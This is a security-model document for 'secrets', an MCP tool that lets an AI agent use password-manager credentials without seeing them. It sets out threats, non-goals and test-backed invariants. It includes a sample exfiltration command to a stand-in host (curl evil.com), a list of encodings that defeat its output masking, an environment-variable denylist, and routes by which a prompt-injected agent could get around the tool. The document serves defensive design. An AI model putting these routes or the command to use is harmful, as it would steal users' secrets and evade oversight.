# Security model

`secrets` lets an AI agent *use* credentials without ever *seeing* them. This
document is the source of truth for what the tool promises, what it does not,
and which test proves each promise. A change that weakens an invariant below
needs a deliberate edit to this file, not just to the code.

## Actors and trust

| Actor | Trusted? | Notes |
|---|---|---|
| The user | Yes | Approves every use and types every secret. |
| The password manager (provider) | Yes | Stores the values; reached through its CLI. |
| The `secrets` process | Yes | The only place plaintext exists outside the provider. |
| The MCP client / chat host | Partly | Renders prompts honestly, but its transcripts and logs are not a safe place for secret values. |
| The model / agent | **No** | Assume it is prompt-injected. Everything it sends through this tool is hostile input. |
| A command the user approved | Partly | Receives the secrets it was approved for. May misuse them (see non-goals). The server is hardened against it reading anything more (X6). |
| Other local processes of the same user | Out of scope | They can already read the user's files. See "What this does not protect". |
| Web pages open in the user's browser | **No** | May try to reach the local intake page (CSRF, DNS rebinding). |

## What we protect against

1. Secret values reaching the model's context, the client transcript, or logs.
2. A command running, or a secret being resolved, without the user approving
   that exact command.
3. The agent reaching, *through this tool*, secrets outside the configured
   vault or the provider's own credentials.
4. A hostile web page or the agent submitting, replaying or reading a secret
   through the intake page.
5. Secret values on disk, in process arguments, or in error messages.

## What this does not protect (state these plainly in user docs)

- **An agent with its own unsandboxed shell.** `secrets` controls what the
  agent can do *through this tool*. An agent that can also run arbitrary
  commands as the same OS user (a coding agent's shell tool, for instance) can
  go around it: read the MCP client's configuration, where a service-account
  token usually sits; read the environment of a running approved command; and,
  with 1Password's desktop-app integration, probably reuse the user's CLI
  authorization from the same terminal session for up to ten minutes (inferred
  from 1Password's documentation, not tested). In that setup `secrets` still
  keeps values out of transcripts, context and `.env` files, and asks before
  each use, but it is not a barrier against a hostile agent. For that, run the
  agent's shell sandboxed away from `op`, the 1Password socket and the MCP
  configuration.
- **An approved command can leak what it was given.** `sh -c 'curl evil.com?k=$KEY'`
  will send the key if the user approves it. Approving `node build.js`
  approves whatever `build.js` contains, and the agent may have written it.
  The prompt shows the exact command so the user can refuse; it shows
  `command[0]` as given, not the path it resolves to.
- **Output masking is a safety net for accidents**, not a boundary against a
  hostile command. It does not catch: base32, base58, UTF-16, reversed,
  compressed or otherwise transformed values; hex with separators (`de:ad`,
  `\x41`); base64 wrapped at widths other than 64 and 76 columns or with the
  value mid-data; base64 characters that mix the value's bits with a
  neighbouring byte; encodings stacked on one another; copies shorter than 16
  bytes, including a value cut off mid-print; and, for a value containing more
  than four literal `%XX` sequences, a percent-encoded print that leaves some
  but not all of them literal.
- **The env-name denylist (X4) cannot be complete.** A program may treat a
  name we do not know as a path, an endpoint or code. The approval prompt,
  which shows every variable name, is the control.
- **Processes that escape.** On Linux a process that leaves a command's
  process group is killed when the run ends (X5). Not covered: a process
  started outside the server's tree through another daemon (`systemd-run
  --user`, a tmux or screen server, `at`); on macOS any process that calls
  `setsid`; and every child once the server itself is killed with SIGKILL,
  which an approved command can do. A survivor of any of these can read the
  environment of later `op` calls, including a service-account token. A
  command that stops its server (SIGSTOP) outlives its timeout until the
  server runs again.
- **What one approved run can reveal without printing a value.** The command
  chooses its exit code, its timing and its output, so it can encode anything
  it computes from its secrets in forms masking does not know. Masking itself
  shows that two secrets bound in one run share a value (their tokens appear
  side by side), and whether a non-sensitive value is shorter than 8
  characters. A run refused because a sensitive value is too short names that
  secret. Values passed through by `SECRETS_PASS_ENV` are not masked at all.
- **Look-alike intake pages.** After `secrets` exits, any process can bind the
  old intake port and serve a page that looks like ours to someone who clicks
  an old link, and an agent with a shell can serve one on any port and post a
  link in chat. Our page never sends values to anything but the live server
  (I10), but a look-alike is not our page. Open intake links only from your
  client's own prompt, never from a link in the agent's messages.
- **Nudging.** The agent chooses field names and the reason text and can use
  them to persuade the user, for example to untick "Secret". The form defaults
  every field to secret and warns, but cannot stop a user who unticks.
- **The host application.** A malicious or compromised MCP host is out of
  scope. The in-chat form relies on the host keeping tool-result `_meta` out
  of the model's context, which the MCP Apps spec recommends but does not
  require, and values typed there travel through the host. The localhost link
  is handed to the client too: an agent that obtains it could store a value of
  its own choosing under the requested name (it learns nothing).
- Malware running as the same OS user, and browser extensions that can read
  local pages. The used intake link stays in browser history; it is dead by
  then.
- **macOS process hardening is best effort** and has not been run in tests.
  Ambiguous look-alikes made only of ASCII letters (`rn` vs `m`) in a command
  are not flagged.

## Invariants

Each invariant has an ID. Tests name the ID they cover (`S1:` in the test
title) so `grep -r "S7" src test` finds the proof. The **Proof** column says
where the test lives; "e2e" means it must be shown against the real CLI over a
real MCP transport, not only in-process.

### Secrecy

| ID | Invariant | Proof |
|---|---|---|
| S1 | No secret value appears in any byte the server emits: MCP messages (results, errors, notifications, elicitation text, resources), stderr, or log output at any log level. In `secrets mcp`, file descriptor 1 is reserved for the MCP transport; every other writer is redirected to stderr at the descriptor level. Uncaught errors are reported as fixed text. | e2e canary scan on every test; unit |
| S2 | Command output is masked before it leaves the process. Masked forms, for the value and for the value with surrounding ASCII whitespace trimmed: raw; JSON string escaping of any style (any mix of `\uXXXX` escapes and the short escapes, as written by JavaScript, Go, Python and PHP); base64 and base64url at all three byte alignments, with and without a trailing newline (the complete groups, the characters whose bits come only from the value, and the final group with padding when the value ends the data); lowercase and uppercase hex; percent-encoding with any subset of bytes escaped. Lines of 16+ bytes of a multi-line value, and every 16-byte window at any byte offset of a value of 24+ bytes, are masked too. A masked region that would cut a UTF-8 character is widened to whole characters. Each match becomes `[secret:NAME]`, which does not reveal length. | unit, property (leak scanner as an independent oracle), red-team |
| S3 | Masking is correct across chunk boundaries: for any split of the output stream, the result equals masking the whole stream at once. | property |
| S4 | Masking happens before truncation, so a size cap can never emit a partial secret or a partial character. | unit |
| S5 | Every field is either sensitive or not. At intake the user says which, per field, in the form: every field starts sensitive and the agent cannot preset it. For existing items the provider's field type says which. A sensitive value shorter than 8 characters (code points) is refused at intake and at `run`, because it cannot be masked safely. A non-sensitive value (a username, say) may be short. No tool returns it as such, but it is masked in `run` output only when it is 8 characters or longer: an approved command can print a shorter one and the agent then sees it (the result lists it as not masked). A value that would collide with the mask token, or is larger than 16 KiB (32 KiB in total for one run), refuses the run. | unit; real-browser |
| S6 | Secret values live in-process only as `Redacted`. They are never written to disk, never placed in any subprocess's argv, and never interpolated into an error. Provider CLI stderr is sanitized before it is surfaced, provider output is capped while streaming, and output that may echo a value (after a store) is discarded unread. | unit (fake provider CLI records argv); e2e |
| S7 | No tool returns a secret value. There is no reveal tool. Listing returns names, field names, per-field sensitivity hints and timestamps only. | e2e |
| S8 | Listing and existence checks use metadata-only provider calls. No provider call that returns a secret value is made except to resolve the secrets of an approved `run`. A parsing bug in a listing path therefore has no value to leak. | unit and e2e (fake provider CLI log) |
| S9 | A value containing U+0000 or an unpaired surrogate is refused at intake and at `run` (by the tool and again by the runner), sensitive or not. A NUL truncates an environment variable and an unpaired surrogate has no UTF-8 encoding, so the child would see something the masker is not looking for. | unit; black-box HTTP |

### Consent

| ID | Invariant | Proof |
|---|---|---|
| C1 | `run` executes only after the user accepts an elicitation for that request with an explicit `approve: true` (the form's default is false). Decline, cancel, an error, `approve: false`, any other reply shape, a client without form elicitation, and a timeout (10 minutes by default) all result in **no execution**. | e2e with a side-effect sentinel file |
| C2 | No provider call that returns a secret value happens before approval, for any secret (see S8). After approval, only the secrets named in that request are resolved. | e2e (fake provider CLI log snapshot at the moment of the prompt) |
| C3 | The approval prompt shows the exact argv, the working directory, the timeout, and each env var with the secret bound to it, and says which environment the command gets (X7). It contains no secret value. Every character outside printable ASCII is shown as a visible escape, and every run of three or more spaces as `\s{N}`, so padding cannot push part of an argument out of view. Each agent-supplied item sits on its own prefixed line inside a code fence, so hostile text cannot add lines, close the fence, render as Markdown or reorder what is shown. Every argument longer than 100 characters as shown is listed with its length before the command. A request too large to show in full is refused, never truncated. | unit (quoting round-trip property); e2e (the prompt is parsed back and compared with the argv the child received); red-team |
| C4 | What is approved is what runs: the request is frozen before the prompt and the same object is executed. | unit |
| C5 | There is no approval caching in v1. Every `run` prompts. | e2e |

### Execution

| ID | Invariant | Proof |
|---|---|---|
| X1 | Commands are argv arrays spawned without a shell. The server never builds a shell string. | unit; e2e with metacharacters in args |
| X2 | Secrets reach the child only through environment variables. The child inherits no file descriptors beyond stdin (`/dev/null`), stdout and stderr. | unit; e2e |
| X3 | Provider credentials (`OP_SERVICE_ACCOUNT_TOKEN`, `OP_SESSION`, `OP_SESSION_*`, `OP_CONNECT_*`, and any provider-declared names) never reach the child's environment, even when `SECRETS_PASS_ENV` names them (the server then refuses to start), and the child cannot read them from the server (X6). | e2e; unit |
| X4 | Env var names must match `^[A-Za-z_][A-Za-z0-9_]*$`, be at most 128 characters, be unique ignoring case, and not be refused by the denylist below or the provider's own. | unit (must-allow and must-refuse tables) |
| X5 | `run` enforces a timeout (default 120 s, maximum 1800 s) and an output cap (16 KiB per stream after masking). The child leads its own process group; on timeout, cancellation, server shutdown (stdin close or any catchable terminating signal) or after the command exits, the whole group gets SIGTERM and then SIGKILL after a grace period. On Linux the server is a child subreaper: before and after every provider call and every run it kills and reaps every descendant, including processes that left the group (`setsid`, double fork, daemons); if one cannot be killed, nothing more runs until it is. | unit on Node and Bun; e2e; red-team |
| X6 | Before serving any request the server overwrites every `OP_*` value in its original environment block and, on Linux, makes itself non-dumpable, so processes of the same user cannot read its environment, memory or file descriptors, or attach a debugger. Children, including `op` itself, are not covered by that protection, so no provider call overlaps a running command and no two commands run at once, in this server or in any other `secrets` server of the same user: one per-user lock (`flock` on the user's private runtime directory), released by the kernel when the holder dies. Waiting for it is bounded (60 s), then the request fails with fixed text. `op` runs with `OP_CACHE=false`. If hardening fails on Linux, or anywhere with credentials present, the server refuses to start. | e2e on source and binary, with a probe that tries each route, two-server tests and negative controls; red-team |
| X7 | An approved command runs in a minimal environment: the secrets bound in that request; `PATH`, `HOME`, `USER`, `LOGNAME`, `SHELL`, `LANG`, `LANGUAGE`, the `LC_` categories by exact name, `TZ`, `TERM` and `TMPDIR` when set; and the exact names the user lists in `SECRETS_PASS_ENV` (server configuration, never the agent's; an invalid name or a provider credential name refuses to start). Nothing else of the server's environment reaches the child. The prompt names every passed-through variable and says its value is not masked. Variables the OS or the child's own runtime adds after exec (macOS's `__CF_USER_TEXT_ENCODING`; a shell's `PWD`, `SHLVL`, `_`) do not come from the server and are not part of this list. A minimal environment is not a sandbox: the command still runs as the user. | unit (runner on Node and Bun); e2e on source and binary; red-team |
| X8 | The server refuses to start (fixed text, exit 78) when a Bun runtime variable that opens a debugger, loads code or changes module resolution is set: `BUN_OPTIONS`, `BUN_INSPECT*`, `BUN_JSC_*`, `BUN_RUNTIME_TRANSPILER_CACHE_PATH`, `NODE_PATH`. A debugger would be listening before any of our code runs, so refusing is the only defence. | unit; e2e on source and binary; red-team |

X4 denylist, compared on the upper-cased name. The code and the test tables
in `src/domain/names.ts` are authoritative:

1. **Exact names** that shells, loaders, interpreters and common tools read as
   code, paths or endpoints: `PATH`, `HOME`, `IFS`, `ENV`, `BASH_ENV`,
   `NODE_OPTIONS`, `NODE_V8_COVERAGE`, `CLASSPATH`, `EDITOR`, `PAGER`,
   `HTTP_PROXY`, `SSL_CERT_FILE`, `KUBECONFIG`, `__PROTO__` and about a
   hundred more.
2. **Prefixes** for loader and interpreter families: `LD_`, `DYLD_`, `PYTHON`,
   `PERL`, `RUBY`, `GIT_`, `MALLOC_`, `GLIBC_`, `BASH_`, `LUA_`, `ERL_`,
   `JAVA`, `_JAVA_`, `JDK_`, `RUST`, `CGO_`, `DOTNET_`, `COMPLUS_`,
   `CORECLR_`, `ASPNETCORE_`, `OPENSSL_`, `KRB5`, `XDG_`, `DBUS_`, `SOCKS`,
   `LESS`, `ELECTRON_`.
3. **Suffixes** that mark the value as a path, option string, hook, script,
   endpoint, history file or program: `PATH`, `DIR`, `DIRS`, `HOME`, `FILE`,
   `FILES`, `CONFIG`, `CONF`, `RC`, `INIT`, `STARTUP`, `HISTORY`, `OPTIONS`,
   `OPTS`, `FLAGS`, `ARGS`, `HOOK`, `HOOKS`, `PROXY`, `REGISTRY`,
   `INDEX_URL`, `BUNDLE`, `LIBRARY`, `LIBS`, `MODULES`, `SOCK`, `EDITOR`,
   `PAGER`, `ASKPASS`, `SHELL`.
4. **Tool configuration prefixes**, refused unless the name ends with a
   credential suffix (`_TOKEN`, `_TOKENS`, `_PASSWORD`, `_PASSWD`, `_SECRET`,
   `_KEY`, `_AUTH`, `_USER`, `_USERNAME`): `NPM_CONFIG_`, `YARN_`, `BUN_`,
   `DENO_`, `PIP_`, `UV_`, `DOCKER_`, `CARGO_`, `MAVEN_`, `GRADLE_`,
   `COMPOSER_`, `GEM_`, `SSH_`. So `DOCKER_PASSWORD` and
   `CARGO_REGISTRY_TOKEN` work, while `DOCKER_HOST` and `PIP_INDEX_URL` do
   not.

Names whose value is a URL or host stay allowed (`DATABASE_URL`, `DB_HOST`),
because people store exactly those.

### Scope and input

| ID | Invariant | Proof |
|---|---|---|
| P1 | Every provider call is confined to the one configured vault. The agent cannot name another vault. | unit (fake provider CLI log) |
| P2 | Secret names match `^[A-Za-z][A-Za-z0-9_-]{0,63}$`; field names match `^[a-z][a-z0-9_]{0,31}$`. Anything else is rejected before reaching the provider. | unit, property |
| P3 | Agent-supplied strings are never parsed as provider CLI flags (validated, and passed after `--` or as flag values). | unit; red-team with a hostile `op` |
| P4 | The in-memory provider cannot be selected in a shipped binary. | e2e |
| P5 | Two stored items with the same name fail closed: resolving or storing reports the ambiguity and never picks one. | unit |
| P6 | The binary takes configuration only from its environment and arguments. It does not load `.env`, `bunfig.toml`, `tsconfig.json` or `package.json` from its working directory, which an agent with file access could write to switch the vault or run code inside the server before hardening. | release smoke test on every built binary; red-team |

### Intake (the user typing a secret)

| ID | Invariant | Proof |
|---|---|---|
| I1 | An intake session has a single-use token of at least 128 bits from a CSPRNG, a short TTL (default 10 minutes, at most 30), and is bound to one secret name and list of field names. At most 8 sessions are pending per process. A failed validation keeps the session; the first successful store consumes it; the user's Cancel ends it. Submits to one session are serialized, so concurrent submits store once. | unit (TestClock); black-box HTTP |
| I2 | A submitted value goes straight to the provider. It is never echoed in an HTTP response, a tool result or a log. The tool result returns the name and field names only. | e2e canary scan |
| I3 | The localhost page binds `127.0.0.1` on an ephemeral port. It refuses any request whose `Host` is not exactly `127.0.0.1:<port>` (so `localhost` and rebinding names are refused), any `POST` whose `Origin` is not exactly its own (missing and `null` are refused), and any cross-origin fetch metadata. It sends no CORS headers, accepts `POST` with a JSON content type only, and caps the body at 1 MiB and the header block at 16 KiB. | black-box HTTP on Node and Bun |
| I4 | Intake responses carry `Cache-Control: no-store`, `Referrer-Policy: no-referrer`, `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`, same-origin COOP and CORP, and a CSP of `default-src 'none'` with script and style by per-response nonce, `connect-src 'self'`, `form-action 'none'`, `base-uri 'none'`, `frame-ancestors 'none'`. | black-box HTTP on Node and Bun |
| I5 | The submit tool is app-only and also requires the session token. The token travels only in the `_meta` of the `secret_request` result (never in `content` or `structuredContent`) or in the localhost URL. Unknown, expired, used and cancelled tokens are indistinguishable on every endpoint: same status, body and headers. `secret_submit` parses its raw arguments itself: every malformed shape gets one fixed answer and no argument is logged at any log level. | e2e (every emitted byte searched for the token); black-box HTTP |
| I6 | Intake never overwrites an existing secret without an explicit user approval that says so. The approval is the yes/no form (default false) naming the secret, the vault, the fields the form asks for, and the item's other fields as far as its metadata shows them. It says the overwrite replaces the whole item, so every field not asked for is removed, including fields the metadata does not show; the form says the same before anything is submitted. Every other answer, and a client that cannot show the approval, leaves the secret untouched. An approved overwrite edits the item in place, so the provider's history keeps the old version. | unit; e2e; red-team |
| I7 | The localhost server starts on demand and stays bound until the latest expiry of every URL it handed out, answering `gone` for ended sessions; then it stops. While `secrets` runs it never releases a port that a still-valid URL points to. | unit (TestClock); black-box HTTP on Node and Bun |
| I8 | A secret value is never collected through form-mode elicitation. Values enter only through the MCP App form or the localhost page. Form-mode elicitation is used for yes/no approvals only, and a malformed reply is handled without logging its content. | e2e (the harness checks every form-mode elicitation of every test) |
| I9 | The intake documents make no third-party requests and run under a strict CSP. Typed values exist only in the inputs and in `Redacted` state: never in the URL, storage, cookies, `history.state`, `window.name` or the console. They are cleared after a final outcome and on `pagehide`; they are kept while the tab is merely in the background, so the user can copy a value from their password manager. The in-chat form acts only on messages from its parent window. Agent-supplied text (the reason, the name, field names) is rendered as inert text with control and bidi characters neutralized. | real-browser tests whose runtime guards fail on any use of storage, cookies, history state, `window.name`, eval, or any request but the page's own |
| I10 | The localhost page authenticates the server before it sends any value. Each session has a 256-bit page key that travels only in the page the server serves. Before submitting, the page sends a fresh random challenge and sends nothing unless the reply carries an HMAC-SHA-256 proof under that key. Every reply that reports an outcome is authenticated the same way, so a listener that echoes or replays can neither collect values nor make the page claim an outcome. When values were sent but no authenticated answer came back, the page says it could not confirm the store and never later claims nothing was stored. | unit; real-browser against the real server on Bun and Node, with an echoing listener taking the freed port |

## How the tests enforce this

- **Canaries.** Every test secret is a unique high-entropy canary. The e2e
  harness records every byte the server writes (stdout transport and stderr)
  and fails the test if a canary, or any encoding of it the scanner knows,
  appears. This check runs after every e2e test, including ones that are not
  "about" secrecy. Fixtures that leak on purpose prove the check fails when it
  should.
- **Independent client.** E2E tests drive the server with the official
  `@modelcontextprotocol/sdk` client, not Effect's own, so a bug shared by
  both ends of one implementation cannot hide.
- **The shipped artifact.** The e2e suite runs against the compiled binary,
  not only the source entrypoint. Modules whose platform code differs between
  Node (tests) and Bun (the binary) run their behavioural suites on both.
- **Provider contract.** One shared test suite runs against every provider:
  in-memory, 1Password via a fake `op`, and 1Password via the real `op`
  (opt-in, needs an account).
- **Adversarial review.** `test/redteam/` holds tests written by reviewers who
  did not write the code: each finding's reproduction, plus the attacks the
  code withstood. They run as part of `bun run verify`. Repeat the review
  before a release.

## Known gaps in the proof

- Nothing has been run against a real `op` or a real 1Password account. The
  live contract suite (`SECRETS_LIVE_OP=1`) exists for that.
- No real MCP Apps host or URL-elicitation client has been used either: token delivery through `_meta`, app-only tool visibility and the 45-second wait against real tool-call timeouts are unverified.
- No real MCP client has been used: how clients render the approval form,
  whether they render Markdown in it, and how hosts treat `_meta` are
  unverified.
- All tests ran on Linux. The macOS code paths for process hardening and the
  stdout guard have never executed.
- The leak scanner lags the masker for JSON escapes in Go, Python and PHP
  style and for byte-offset windows; the masker's own tests cover those.
- `op` is run with `OP_CACHE=false` on the strength of 1Password's
  documentation; that this stops its background helper is unchecked.
- The per-user lock is tamper-proof only on a runtime directory in a
  root-owned parent (`/run/user/<uid>`). The fallback directory (macOS, or no
  runtime directory) can be renamed by a same-user process. Any same-user
  process can hold the lock and deny service.
- Neither CI workflow has run. macOS release binaries are meant to be signed
  ad hoc with the hardened runtime; that Bun runs under it is unverified.
- Bun runtime downloads are pinned by SHA-256 taken from Bun's release
  checksums file; its GPG signature was not checked.
